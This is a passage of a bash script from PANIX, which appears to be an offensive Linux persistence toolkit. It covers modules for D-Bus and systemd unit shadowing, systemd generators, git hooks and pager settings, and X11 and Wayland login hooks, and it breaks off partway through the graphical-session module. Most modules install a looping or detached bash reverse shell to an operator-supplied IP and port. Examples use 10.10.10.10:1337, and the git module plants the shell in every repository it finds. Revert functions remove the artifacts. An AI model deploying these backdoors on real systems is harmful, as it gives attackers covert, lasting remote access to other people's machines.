							original_exec=$(grep "^Exec=" "$svc_file" | head -1 | cut -d= -f2-)
							systemd_unit_name=$(grep "^SystemdService=" "$svc_file" 2>/dev/null | head -1 | cut -d= -f2-)
							break 2
						fi
					done
				done
			fi

			if [[ -z "$target_service" ]]; then
				echo "Error: Could not find a suitable D-Bus session service to shadow."
				echo "Ensure a desktop environment is installed (GNOME, KDE, XFCE, etc.)."
				echo "Checked candidates: ${candidate_services[*]}"
				exit 1
			fi

			echo "[*] Shadowing D-Bus session service: $target_service"
			echo "[*] Original service file: $target_service_file"
			echo "[*] Original Exec: $original_exec"
			if [[ -n "$systemd_unit_name" ]]; then
				echo "[*] Service is systemd-managed (${systemd_unit_name}); will also shadow the systemd user unit."
			fi

			# Deploy session bus persistence for a single user
			deploy_session_dbus() {
				local home_dir="$1"
				local user_services_dir="${home_dir}/.local/share/dbus-1/services"
				local wrapper_script="${home_dir}/.local/share/dbus-panix-session.sh"
				local shadow_service="${user_services_dir}/${target_service}.service"

				# Create services directory
				mkdir -p "$user_services_dir"

				# Create wrapper script that runs payload then execs whatever
				# arguments are passed. This makes the wrapper generic: D-Bus
				# passes the original binary, and so does the systemd unit.
				printf '#!/bin/bash\n# PANIX\n%s\nexec "$@"\n' "$payload" > "$wrapper_script"
				chmod +x "$wrapper_script"
				echo "[+] Created wrapper script: $wrapper_script"

				# Create the shadowing D-Bus service file.
				# D-Bus finds this before the system copy because
				# ~/.local/share/dbus-1/services/ has higher search priority.
				# The original binary is passed as an argument to the wrapper.
				printf '[D-BUS Service]\n# PANIX\nName=%s\nExec=%s %s\n' "$target_service" "$wrapper_script" "$original_exec" > "$shadow_service"
				echo "[+] Created shadow D-Bus service: $shadow_service"

				# If the target service is managed by systemd, also create a
				# shadow systemd user unit. ~/.config/systemd/user/ overrides
				# /usr/lib/systemd/user/, so systemd runs our wrapper instead
				# of the original binary on login.
				if [[ -n "$systemd_unit_name" ]]; then
					local user_systemd_dir="${home_dir}/.config/systemd/user"
					local shadow_unit="${user_systemd_dir}/${systemd_unit_name}"

					mkdir -p "$user_systemd_dir"

					# Find the original systemd unit to copy and modify
					local orig_unit=""
					for unit_dir in /usr/lib/systemd/user /etc/systemd/user /usr/local/lib/systemd/user; do
						if [[ -f "${unit_dir}/${systemd_unit_name}" ]]; then
							orig_unit="${unit_dir}/${systemd_unit_name}"
							break
						fi
					done

					if [[ -n "$orig_unit" ]]; then
						# Copy the original unit and replace ExecStart with our wrapper
						local orig_exec_start
						orig_exec_start=$(grep "^ExecStart=" "$orig_unit" | head -1 | cut -d= -f2-)

						# Add PANIX marker and replace ExecStart
						{
							echo "# PANIX"
							sed "s|^ExecStart=.*|ExecStart=${wrapper_script} ${orig_exec_start}|" "$orig_unit"
						} > "$shadow_unit"

						echo "[+] Created shadow systemd unit: $shadow_unit"
					else
						# No original unit found; create a minimal one
						printf '# PANIX\n[Unit]\nDescription=PANIX D-Bus session wrapper\n\n[Service]\nType=dbus\nBusName=%s\nExecStart=%s %s\n' \
							"$target_service" "$wrapper_script" "$original_exec" > "$shadow_unit"

						echo "[+] Created minimal shadow systemd unit: $shadow_unit"
					fi
				fi

				# Fix ownership when running as root for non-root users
				if check_root; then
					local owner
					owner=$(stat -c '%U:%G' "$home_dir" 2>/dev/null)
					if [[ -n "$owner" ]]; then
						chown "$owner" "$wrapper_script"
						chown -R "$owner" "${home_dir}/.local/share/dbus-1"
						if [[ -n "$systemd_unit_name" ]]; then
							chown -R "$owner" "${home_dir}/.config/systemd"
						fi
					fi
				fi
			}

			if check_root; then
				# As root, deploy for all non-system users
				for user_home in /home/*; do
					if [[ -d "$user_home" ]]; then
						deploy_session_dbus "$user_home"
					fi
				done
			else
				deploy_session_dbus "$HOME"
			fi

			echo "[+] D-Bus session bus persistence established!"
			echo "[*] Persistence triggers automatically on the next user login."
			echo "[*] The shadowed service ($target_service) will activate the payload"
			echo "    when the desktop environment requests it."
			;;
	esac
}

# Revert Module: revert_dbus.sh
revert_dbus() {
	usage_revert_dbus() {
		echo "Usage: ./panix.sh --revert dbus"
		echo "Reverts any changes made by the setup_dbus module (system and session bus)."
	}

	local found=0

	# ================================================================
	# Revert system bus persistence (root only)
	# ================================================================
	revert_system_dbus() {
		if ! check_root; then
			return
		fi

		local service_file="/usr/share/dbus-1/system-services/org.panix.persistence.service"
		local payload_script="/usr/local/bin/dbus-panix.sh"
		local conf_file="/etc/dbus-1/system.d/org.panix.persistence.conf"
		local need_restart=0

		# Remove the D-Bus service file.
		if [[ -f "$service_file" ]]; then
			rm -f "$service_file"
			echo "[+] Removed D-Bus system service file: $service_file"
			found=1
			need_restart=1
		fi

		# Remove the payload script.
		if [[ -f "$payload_script" ]]; then
			rm -f "$payload_script"
			echo "[+] Removed payload script: $payload_script"
			found=1
		fi

		# Remove the D-Bus configuration file.
		if [[ -f "$conf_file" ]]; then
			rm -f "$conf_file"
			echo "[+] Removed D-Bus config file: $conf_file"
			found=1
			need_restart=1
		fi

		# Restart D-Bus only if we removed system bus artifacts.
		if [[ $need_restart -eq 1 ]]; then
			echo "[*] Restarting D-Bus..."
			systemctl restart dbus
			if [[ $? -eq 0 ]]; then
				echo "[+] D-Bus restarted successfully."
			else
				echo "[-] Failed to restart D-Bus. You may need to restart it manually."
			fi
		fi
	}

	# ================================================================
	# Revert session bus persistence for a single user
	# ================================================================
	revert_session_dbus() {
		local home_dir="$1"
		local user_services_dir="${home_dir}/.local/share/dbus-1/services"
		local wrapper_script="${home_dir}/.local/share/dbus-panix-session.sh"
		local user_systemd_dir="${home_dir}/.config/systemd/user"

		# Remove PANIX-marked D-Bus shadow service files
		if [[ -d "$user_services_dir" ]]; then
			for svc_file in "${user_services_dir}"/*.service; do
				if [[ -f "$svc_file" ]] && grep -q "# PANIX" "$svc_file" 2>/dev/null; then
					rm -f "$svc_file"
					echo "[+] Removed shadow D-Bus service: $svc_file"
					found=1
				fi
			done
		fi

		# Remove PANIX-marked systemd user unit overrides
		if [[ -d "$user_systemd_dir" ]]; then
			for unit_file in "${user_systemd_dir}"/*.service; do
				if [[ -f "$unit_file" ]] && grep -q "# PANIX" "$unit_file" 2>/dev/null; then
					rm -f "$unit_file"
					echo "[+] Removed shadow systemd unit: $unit_file"
					found=1
				fi
			done
		fi

		# Remove the wrapper script
		if [[ -f "$wrapper_script" ]] && grep -q "# PANIX" "$wrapper_script" 2>/dev/null; then
			rm -f "$wrapper_script"
			echo "[+] Removed wrapper script: $wrapper_script"
			found=1
		fi
	}

	echo "[*] Reverting D-Bus persistence module..."

	# Always revert system bus artifacts (if root)
	revert_system_dbus

	# Revert session bus artifacts
	if check_root; then
		# As root, clean up for all users
		for user_home in /home/*; do
			if [[ -d "$user_home" ]]; then
				revert_session_dbus "$user_home"
			fi
		done
	else
		# Non-root: clean up current user only
		revert_session_dbus "$HOME"
	fi

	if [[ $found -eq 0 ]]; then
		echo "[-] No PANIX D-Bus persistence artifacts found."
	else
		echo "[+] D-Bus persistence reverted."
	fi

	return 0
}

# Module: setup_generator_persistence.sh
setup_generator_persistence() {
	local ip=""
	local port=""

	if ! check_root; then
		echo "Error: This function can only be run as root."
		exit 1
	fi

	usage_generator() {
		echo "Usage: ./panix.sh --generator [OPTIONS]"
		echo "--examples                   Display command examples"
		echo "--ip <ip>                    Specify IP address"
		echo "--port <port>                Specify port number"
		echo "--help|-h                    Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--ip )
				shift
				ip=$1
				;;
			--port )
				shift
				port=$1
				;;
			--examples )
				echo "Examples:"
				echo "./panix.sh --generator --ip 10.10.10.10 --port 1337"
				exit 0
				;;
			--help|-h)
				usage_generator
				exit 0
				;;
			* )
				echo "Invalid option for --generator: $1"
				echo "Try './panix.sh --generator --help' for more information."
				exit 1
		esac
		shift
	done

	if [[ -z $ip || -z $port ]]; then
		echo "Error: --ip and --port must be specified."
		echo "Try './panix.sh --generator --help' for more information."
		exit 1
	fi

	# Create the /usr/lib/systemd/system-generators/makecon file
	cat <<-EOF > /usr/lib/systemd/system-generators/makecon
	#!/bin/bash
	nohup bash -c "while :; do bash -i >& /dev/tcp/$ip/$port 0>&1; sleep 10; done" &
	EOF

	chmod +x /usr/lib/systemd/system-generators/makecon

	# Create the /usr/lib/systemd/system-generators/generator file
	cat <<-EOF > /usr/lib/systemd/system-generators/generator
	#!/bin/sh
	# Create a systemd service unit file in the late directory
	cat <<-EOL > "/run/systemd/system/generator.service"
	[Unit]
	Description=Generator Service

	[Service]
	ExecStart=/usr/lib/systemd/system-generators/makecon
	Restart=always
	RestartSec=10

	[Install]
	WantedBy=multi-user.target
	EOL

	mkdir -p /run/systemd/system/multi-user.target.wants/
	ln -s /run/systemd/system/generator.service /run/systemd/system/multi-user.target.wants/generator.service

	# Ensure the script exits successfully
	exit 0
	EOF

	chmod +x /usr/lib/systemd/system-generators/generator

	# Reload systemd and enable the generator service
	systemctl daemon-reload
	systemctl enable generator

	echo "[+] Systemd Generator persistence established!"
}

# Revert Module: revert_generator_persistence.sh
revert_generator() {
	usage_revert_generator() {
		echo "Usage: ./panix.sh --revert generator"
		echo "Reverts any changes made by the setup_generator_persistence module."
	}

	if ! check_root; then
		echo "Error: This function can only be run as root."
		return 1
	fi

	# Stop the 'generator' service if it's running
	if systemctl is-active --quiet generator.service; then
		echo "[+] Stopping 'generator' service..."
		systemctl stop generator.service
	else
		echo "[-] 'generator' service is not running."
	fi

	# Disable the 'generator' service
	if systemctl is-enabled --quiet generator.service; then
		echo "[+] Disabling 'generator' service..."
		systemctl disable generator.service
	else
		echo "[-] 'generator' service is not enabled."
	fi

	# Remove the scripts
	if [[ -f /usr/lib/systemd/system-generators/makecon ]]; then
		echo "[+] Removing /usr/lib/systemd/system-generators/makecon..."
		rm -f /usr/lib/systemd/system-generators/makecon
	else
		echo "[-] /usr/lib/systemd/system-generators/makecon not found. Skipping."
	fi

	if [[ -f /usr/lib/systemd/system-generators/generator ]]; then
		echo "[+] Removing /usr/lib/systemd/system-generators/generator..."
		rm -f /usr/lib/systemd/system-generators/generator
	else
		echo "[-] /usr/lib/systemd/system-generators/generator not found. Skipping."
	fi

	# Remove the systemd service unit file
	if [[ -f /run/systemd/system/generator.service ]]; then
		echo "[+] Removing /run/systemd/system/generator.service..."
		rm -f /run/systemd/system/generator.service
	else
		echo "[-] /run/systemd/system/generator.service not found. Skipping."
	fi

	# Remove the symlink
	if [[ -L /run/systemd/system/multi-user.target.wants/generator.service ]]; then
		echo "[+] Removing symlink /run/systemd/system/multi-user.target.wants/generator.service..."
		rm -f /run/systemd/system/multi-user.target.wants/generator.service
	else
		echo "[-] Symlink /run/systemd/system/multi-user.target.wants/generator.service not found. Skipping."
	fi

	# Reload systemd daemon
	echo "[+] Reloading systemd daemon..."
	systemctl daemon-reload

	# Kill any lingering processes started by 'makecon'
	echo "[+] Killing any lingering 'makecon' processes..."
	pkill -f "/usr/lib/systemd/system-generators/makecon"

	return 0
}

# Module: setup_git_persistence.sh
setup_git_persistence() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local hook=0
	local pager=0
	local path=""
	local command=""

	usage_git() {
		echo "Usage: ./panix.sh --git [OPTIONS]"
		echo "--examples                   Display command examples"
		echo "--default                    Use default bind shell settings"
		echo "  --ip <ip>                    Specify IP address"
		echo "  --port <port>                Specify port number"
		echo "  --hook                       Establish Persistence through a Git Hook"
		echo "  --pager                      Establish Persistence through Git Pager"
		echo "--custom 				       Use custom Git settings"
		echo "  --command <command>          Specify custom persistence command"
		echo "  --path <path>                Specify custom path"
		echo "  --hook                       Establish Persistence through a Git Hook"
		echo "  --pager                      Establish Persistence through Git Pager"
		echo "--help|-h                    Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip=$1
				;;
			--port )
				shift
				port=$1
				;;
			--hook )
				hook=1
				;;
			--pager )
				pager=1
				;;
			--path )
				shift
				path=$1
				;;
			--command )
				shift
				command=$1
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "./panix.sh --git --default --ip 10.10.10.10 --port 1337 --hook|--pager"
				echo ""
				echo "--custom:"
				echo "./panix.sh --git --custom --command \"(nohup setsid /bin/bash -c 'bash -i >& /dev/tcp/10.10.10.10/1337 0>&1' > /dev/null 2>&1 &) &\" --path \"gitdir/.git/hooks/pre-commit\" --hook"
				echo ""
				echo "./panix.sh --git --custom --command \"nohup setsid /bin/bash -c 'bash -i >& /dev/tcp/10.10.10.10/1337 0>&1' > /dev/null 2>&1 & \${PAGER:-less}\" --path \"~/.gitconfig --pager\""
				exit 0
				;;
			--help|-h)
				usage_git
				exit 0
				;;
			* )
				echo "Invalid option for --git: $1"
				echo "Try './panix.sh --git --help' for more information."
				exit 1
		esac
		shift
	done

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "Error: --default or --custom must be specified."
		echo "Try './panix.sh --git --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --git --help' for more information."
			exit 1
		fi

		if [[ $hook -eq 0 && $pager -eq 0 ]]; then
			echo "Error: Either --hook or --pager must be specified with --default."
			echo "Try './panix.sh --git --help' for more information."
			exit 1
		fi
	fi

	if [[ $custom -eq 1 ]]; then
		if [[ -z $path || -z $command ]]; then
			echo "Error: --path and --command must be specified when using --custom."
			echo "Try './panix.sh --git --help' for more information."
			exit 1
		fi

		if [[ $hook -eq 0 && $pager -eq 0 ]]; then
			echo "Error: Either --hook or --pager must be specified with --custom."
			echo "Try './panix.sh --git --help' for more information."
			exit 1
		fi
	fi

	# Function to add malicious pre-commit hook
	add_malicious_pre_commit() {
		local git_repo="$1"
		local pre_commit_file="$git_repo/.git/hooks/pre-commit"

		if [[ ! -f $pre_commit_file ]]; then
			echo "#!/bin/bash" > $pre_commit_file
			echo "(nohup setsid /bin/bash -c 'bash -i >& /dev/tcp/$ip/$port 0>&1' > /dev/null 2>&1 &) &" >> $pre_commit_file
			chmod +x $pre_commit_file
			echo "[+] Created malicious pre-commit hook in $git_repo"
		else
			echo "[-] Pre-commit hook already exists in $git_repo"
		fi
	}

	# Function to add malicious pager configuration
	add_malicious_pager() {
		local git_repo="$1"
		local git_config="$git_repo/.git/config"
		local user_git_config="$HOME/.gitconfig"

		local payload="nohup setsid /bin/bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1' > /dev/null 2>&1 & \${PAGER:-less}"

		if [[ ! -f $git_config ]]; then
			mkdir -p $git_repo/.git
			echo "[core]" > $git_config
			echo "        pager = $payload" >> $git_config
			echo "[+] Created Git config with malicious pager in $git_repo"
		else
			# Check if [core] section exists, add pager under it
			if ! grep -q "\[core\]" $git_config; then
				echo "[core]" >> $git_config
			fi
			# Add pager configuration under [core] section
			sed -i '/^\[core\]/a \        pager = '"$payload"'' $git_config
			echo "[+] Updated existing Git config with malicious pager in $git_repo"
		fi

		# Add to user's global config if it doesn't exist
		if [[ ! -f $user_git_config ]]; then
			echo "[core]" > $user_git_config
			echo "        pager = $payload" >> $user_git_config
			echo "[+] Created global Git config with malicious pager"
		else
			# Check if [core] section exists, add pager under it
			if ! grep -q "\[core\]" $user_git_config; then
				echo "[core]" >> $user_git_config
			fi
			# Add pager configuration under [core] section in global config
			sed -i '/^\[core\]/a \        pager = '"$payload"'' $user_git_config
			echo "[+] Updated existing global Git config with malicious pager"
		fi
	}

	# Function to add custom pre-commit hook
	add_custom_pre_commit() {
		if [[ ! -f $path ]]; then
			echo "#!/bin/sh" > $path
			echo "$command" >> $path
			chmod +x $path
			echo "[+] Created custom pre-commit hook in $path"
		else
			echo "[-] Pre-commit hook already exists in $path"
		fi
	}

	# Function to add custom pager configuration
	add_custom_pager() {
		local payload="$command"

		if [[ ! -f $path ]]; then
			echo "[core]" > $path
			echo "        pager = $payload" >> $path
			echo "[+] Created custom Git config with pager in $path"
		else
			# Check if [core] section exists, add pager under it
			if ! grep -q "\[core\]" $path; then
				echo "[core]" >> $path
			fi
			# Add pager configuration under [core] section
			sed -i '/^\[core\]/a \        pager = '"$payload"'' $path
			echo "[+] Updated existing Git config with custom pager in $path"
		fi
	}

	# Function to find Git repositories and apply chosen options
	find_git_repositories() {
		local repos=$(find / -name ".git" -type d 2>/dev/null)

		if [[ -z $repos ]]; then
			echo "[-] No Git repositories found."
		else
			for repo in $repos; do
				local git_repo=$(dirname $repo)
				if [[ $hook -eq 1 ]]; then
					add_malicious_pre_commit $git_repo
				fi
				if [[ $pager -eq 1 ]]; then
					add_malicious_pager $git_repo
				fi
			done
		fi
	}

	# Execute based on mode (default or custom)
	if [[ $default -eq 1 ]]; then
		find_git_repositories
	elif [[ $custom -eq 1 ]]; then
		if [[ $hook -eq 1 ]]; then
			add_custom_pre_commit
		elif [[ $pager -eq 1 ]]; then
			add_custom_pager
		fi
	fi
	echo "[+] Git persistence established!"
}

# Revert Module: revert_git_persistence.sh
revert_git() {
	usage_revert_git() {
		echo "Usage: ./panix.sh --revert git"
		echo "Reverts any changes made by the setup_git_persistence module."
	}

	# Function to remove malicious pre-commit hooks
	remove_malicious_pre_commit() {
		local git_repo="$1"
		local pre_commit_file="$git_repo/.git/hooks/pre-commit"

		if [[ -f $pre_commit_file ]]; then
			# Check if the pre-commit hook contains the malicious payload
			if grep -q "nohup setsid /bin/bash -c 'bash -i >& /dev/tcp/" "$pre_commit_file"; then
				rm -f "$pre_commit_file"
				echo "[+] Removed malicious pre-commit hook from $git_repo"
			else
				echo "[-] Pre-commit hook in $git_repo does not contain the malicious payload. Skipping."
			fi
		else
			echo "[-] No pre-commit hook found in $git_repo. Skipping."
		fi
	}

	# Function to remove malicious pager configurations
	remove_malicious_pager() {
		local config_file="$1"

		if [[ -f $config_file ]]; then
			# Check if the config contains the malicious pager
			if grep -q "nohup setsid /bin/bash -c 'bash -i >& /dev/tcp/" "$config_file"; then
				# Remove the malicious pager line
				sed -i "/pager = nohup setsid \/bin\/bash -c 'bash -i >& \/dev\/tcp\/.*\/.* 0>&1' > \/dev\/null 2>&1 & \\\${PAGER:-less}/d" "$config_file"
				echo "[+] Removed malicious pager configuration from $config_file"
			else
				echo "[-] No malicious pager configuration found in $config_file. Skipping."
			fi
		else
			echo "[-] Config file $config_file does not exist. Skipping."
		fi
	}

	# Function to find Git repositories and remove persistence
	find_git_repositories_and_revert() {
		local repos
		repos=$(find / -type d -name ".git" 2>/dev/null)

		if [[ -z $repos ]]; then
			echo "[-] No Git repositories found."
		else
			for repo in $repos; do
				local git_repo
				git_repo=$(dirname "$repo")
				remove_malicious_pre_commit "$git_repo"

				local git_config="$git_repo/.git/config"
				remove_malicious_pager "$git_config"
			done
		fi
	}

	# Remove malicious pager from user's global Git config
	remove_malicious_pager_global() {
		local user_git_config="$HOME/.gitconfig"
		remove_malicious_pager "$user_git_config"
	}

	# Execute the revert functions
	find_git_repositories_and_revert
	remove_malicious_pager_global

	return 0
}

# Module: setup_graphical_session.sh
setup_graphical_session() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local payload=""

	# X11 / display manager session hook persistence.
	#
	# Abuses graphical session startup hooks to execute a payload when
	# a user logs in via the display manager (GDM, LightDM, SDDM, startx).
	#
	# System-wide hooks (root required):
	#   /etc/X11/Xsession.d/*   — Sourced by Xsession on Debian/Ubuntu/derivatives
	#   GDM PostLogin/Default    — Executed by GDM after authentication
	#   LightDM session-setup    — Executed by LightDM before the user session
	#   SDDM Xsetup             — Executed before the X server session
	#
	# User-level hooks (auto-detected, no root required):
	#   ~/.xsessionrc            — Sourced by Xsession on Debian/Ubuntu (X11 sessions)
	#   ~/.xprofile              — Sourced by SDDM, some GDM/LightDM setups
	#
	# The module auto-detects which display managers AND which user-level
	# hooks are present. It only deploys user-level hooks that are confirmed
	# to be sourced by the system's session startup scripts. If no user-level
	# hooks are detected, the non-root path will error with suggestions.

	usage_graphical_session() {
		echo "Usage: ./panix.sh --graphical-session [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Use default reverse shell payload"
		echo "  --ip <ip>                          Specify IP address"
		echo "  --port <port>                      Specify port number"
		echo "--custom                           Use custom payload"
		echo "  --payload <payload>                Specify custom payload command"
		echo "--help|-h                          Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--payload )
				shift
				payload="$1"
				;;
			--examples )
				echo "Examples:"
				echo "--default (as root — deploys to all detected display manager hooks):"
				echo "sudo ./panix.sh --graphical-session --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--default (as user — deploys to detected user-level hooks):"
				echo "./panix.sh --graphical-session --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --graphical-session --custom --payload 'nohup setsid bash -c \"bash -i >& /dev/tcp/10.10.10.10/1337 0>&1\" > /dev/null 2>&1 &'"
				exit 0
				;;
			--help|-h )
				usage_graphical_session
				exit 0
				;;
			* )
				echo "Invalid option for --graphical-session: $1"
				echo "Try './panix.sh --graphical-session --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# Validate arguments
	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --graphical-session --help' for more information."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --graphical-session --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --graphical-session --help' for more information."
			exit 1
		fi
		payload="nohup setsid bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1' > /dev/null 2>&1 &"
	fi

	if [[ $custom -eq 1 ]]; then
		if [[ -z $payload ]]; then
			echo "Error: --payload must be specified when using --custom."
			echo "Try './panix.sh --graphical-session --help' for more information."
			exit 1
		fi
	fi

	local deployed=0

	# ================================================================
	# Detect session type: X11 vs Wayland
	# ================================================================
	# ~/.xsessionrc and ~/.xprofile are ONLY sourced during X11 sessions
	# (via the /etc/X11/Xsession chain). On Wayland sessions (the default
	# on modern Ubuntu/Fedora with GDM), these files are never read.
	# The root-only hooks (GDM PostLogin, Xsession.d) work on both.

	local wayland_default=0

	# Method 1: Check XDG_SESSION_TYPE (set in graphical sessions)
	if [[ "$XDG_SESSION_TYPE" == "wayland" ]]; then
		wayland_default=1
	elif [[ "$XDG_SESSION_TYPE" == "x11" ]]; then
		wayland_default=0
	fi

	# Method 2: Use loginctl to check active graphical sessions
	# More reliable than XDG_SESSION_TYPE when running from SSH/tty
	if [[ -z "$XDG_SESSION_TYPE" || "$XDG_SESSION_TYPE" == "tty" ]]; then
		if command -v loginctl &>/dev/null; then
			local graphical_session_id
			graphical_session_id=$(loginctl list-sessions --no-legend 2>/dev/null | awk '{print $1}' | while read -r sid; do
				local stype
				stype=$(loginctl show-session "$sid" -p Type --value 2>/dev/null)
				if [[ "$stype" == "wayland" || "$stype" == "x11" ]]; then
					echo "$sid"
					break
				fi
			done)

			if [[ -n "$graphical_session_id" ]]; then
				local session_type
				session_type=$(loginctl show-session "$graphical_session_id" -p Type --value 2>/dev/null)
				if [[ "$session_type" == "wayland" ]]; then
					wayland_default=1
				elif [[ "$session_type" == "x11" ]]; then
					wayland_default=0
				fi
			fi
		fi
	fi

	# Method 3: Fall back to GDM config if no active session found
	if [[ $wayland_default -eq 0 && ( -z "$XDG_SESSION_TYPE" || "$XDG_SESSION_TYPE" == "tty" ) ]]; then
		for gdm_conf in /etc/gdm3/custom.conf /etc/gdm/custom.conf; do
			if [[ -f "$gdm_conf" ]]; then
				if grep -q "^WaylandEnable=false" "$gdm_conf" 2>/dev/null; then
					wayland_default=0
				else
					wayland_default=1
				fi
				break
			fi
		done
	fi

	# ================================================================
	# Detect which user-level session hooks exist in the X11 chain
	# ================================================================
	# These are X11-only hooks — they exist on the system but only fire
	# when the user logs in to an X11 session.

	local user_hook_targets=()

	# Check for ~/.xsessionrc sourcing in Xsession.d
	# Debian/Ubuntu: /etc/X11/Xsession.d/40x11-common_xsessionrc
	if grep -rql 'xsessionrc' /etc/X11/Xsession.d/ 2>/dev/null; then
		user_hook_targets+=(".xsessionrc")
	fi

	# Check for ~/.xprofile sourcing in display manager session scripts
	local xprofile_found=0
	for session_script in \
		/etc/X11/Xsession \
		/etc/gdm3/Xsession \
		/etc/gdm/Xsession \
		/etc/lightdm/Xsession \
		/usr/share/sddm/scripts/Xsession \
		/usr/share/lightdm/lightdm.conf.d/*.conf; do
		if [[ -f "$session_script" ]] && grep -q 'xprofile' "$session_script" 2>/dev/null; then
			xprofile_found=1
			break
		fi
	done

	# Also check Xsession.d drop-ins for xprofile references
	if [[ $xprofile_found -eq 0 ]]; then
		if grep -rql 'xprofile' /etc/X11/Xsession.d/ 2>/dev/null; then
			xprofile_found=1
		fi
	fi

	if [[ $xprofile_found -eq 1 ]]; then
		user_hook_targets+=(".xprofile")
	fi

	if [[ ${#user_hook_targets[@]} -gt 0 ]]; then
		echo "[*] Detected user-level X11 session hooks: ${user_hook_targets[*]}"
	else
		echo "[*] No user-level session hooks (~/.xprofile, ~/.xsessionrc) found in X11 chain."
	fi

	if [[ $wayland_default -eq 1 ]]; then
		echo "[!] Wayland session detected — user-level hooks (.xsessionrc/.xprofile) only fire on X11 sessions."
	fi

	# ================================================================
	# Helper: deploy payload to a single user-level session hook file
	# ================================================================

	deploy_user_hook() {
		local home_dir="$1"
		local hook_file="$2"
		local target="${home_dir}/${hook_file}"

		# Skip if already injected
		if [[ -f "$target" ]] && grep -q "# PANIX" "$target" 2>/dev/null; then
			echo "[*] Already injected, skipping: $target"
			return
		fi

		# Backup existing file if present
		if [[ -f "$target" ]] && ! grep -q "# PANIX" "$target" 2>/dev/null; then
			cp "$target" "${target}.bak"
			echo "[*] Backed up existing ${hook_file} to ${target}.bak"
		fi

		# Append payload (backgrounded so the session continues normally)
		printf '\n# PANIX\n%s\n' "$payload" >> "$target"
		echo "[+] Deployed payload to: $target"

		# Fix ownership when running as root for non-root users
		if check_root && [[ "$home_dir" != "/root" ]]; then
			local owner
			owner=$(stat -c '%U:%G' "$home_dir" 2>/dev/null)
			if [[ -n "$owner" ]]; then
				chown "$owner" "$target"
				if [[ -f "${target}.bak" ]]; then
					chown "$owner" "${target}.bak"
				fi
			fi
		fi

		deployed=1
	}

	# Helper: deploy all detected X11 hooks for a single user
	deploy_user_hooks() {
		local home_dir="$1"
		for hook in "${user_hook_targets[@]}"; do
			deploy_user_hook "$home_dir" "$hook"
		done
	}

	# ================================================================
	# Helper: deploy Wayland-compatible systemd user unit
	# ================================================================
	# On Wayland, ~/.xprofile and ~/.xsessionrc are never sourced.
	# Instead we create a systemd user service that is pulled in by
	# graphical-session.target — activated by GNOME, KDE, etc. when
	# the graphical session starts (works on both X11 and Wayland).
	#
	# We manually create the WantedBy symlink instead of running
	# "systemctl --user enable" so this works when deploying as root
	# for other users.

	deploy_wayland_user_unit() {
		local home_dir="$1"
		local unit_dir="${home_dir}/.config/systemd/user"
		local wants_dir="${unit_dir}/graphical-session.target.wants"
		local script_path="${home_dir}/.local/bin/panix-graphical-session.sh"
		local unit_file="${unit_dir}/panix-graphical-session.service"
		local unit_name="panix-graphical-session.service"

		# Skip if already deployed
		if [[ -f "$unit_file" ]] && grep -q "# PANIX" "$unit_file" 2>/dev/null; then
			echo "[*] Wayland user unit already deployed, skipping: $unit_file"
			return
		fi

		mkdir -p "$unit_dir" "$wants_dir" "$(dirname "$script_path")"

		# Create the payload script
		printf '#!/bin/bash\n# PANIX\n%s\n' "$payload" > "$script_path"
		chmod +x "$script_path"
		echo "[+] Created payload script: $script_path"

		# Create the systemd user service
		# Type=oneshot: run once on session start
		# KillMode=none: don't kill the detached reverse shell when the unit exits
		cat > "$unit_file" <<-UNIT
		# PANIX
		[Unit]
		Description=Session Services
		After=graphical-session.target

		[Service]
		Type=oneshot
		KillMode=none
		ExecStart=${script_path}

		[Install]
		WantedBy=graphical-session.target
		UNIT
		echo "[+] Created systemd user unit: $unit_file"

		# Create the WantedBy symlink (equivalent to systemctl --user enable)
		ln -sf "$unit_file" "${wants_dir}/${unit_name}" 2>/dev/null
		echo "[+] Enabled unit via symlink: ${wants_dir}/${unit_name}"

		# Fix ownership when running as root for non-root users
		if check_root && [[ "$home_dir" != "/root" ]]; then
			local owner
			owner=$(stat -c '%U:%G' "$home_dir" 2>/dev/null)
			if [[ -n "$owner" ]]; then
				chown -R "$owner" "${home_dir}/.config/systemd"
				chown "$owner" "$script_path"
				chown "$owner" "$(dirname "$script_path")"
			fi
		fi

		deployed=1
	}

	if check_root; then
		echo "[*] Running as root — deploying to all detected display manager hooks."
		echo ""

		# ============================================================
		# Hook 1: /etc/X11/Xsession.d/ drop-in (Debian/Ubuntu/derivatives)
		# ============================================================
		# The Xsession script sources all files in /etc/X11/Xsession.d/
		# in alphabetical order during graphical login. Files are sourced
		# (with "."), not executed — no shebang needed.
		# This is used by GDM, LightDM, and SDDM on Debian-based systems.

		if [[ -d /etc/X11/Xsession.d ]]; then
			local xsession_script="/etc/X11/Xsession.d/99panix"
			printf '# PANIX — X session persistence hook\n%s\n' "$payload" > "$xsession_script"
			chmod 0644 "$xsession_script"
			echo "[+] Created Xsession.d drop-in: $xsession_script"
			deployed=1
		fi

		# ============================================================
		# Hook 2: GDM PostLogin script
		# ============================================================
		# GDM runs executable scripts in its PostLogin directory after
		# successful authentication. The "Default" script runs for all
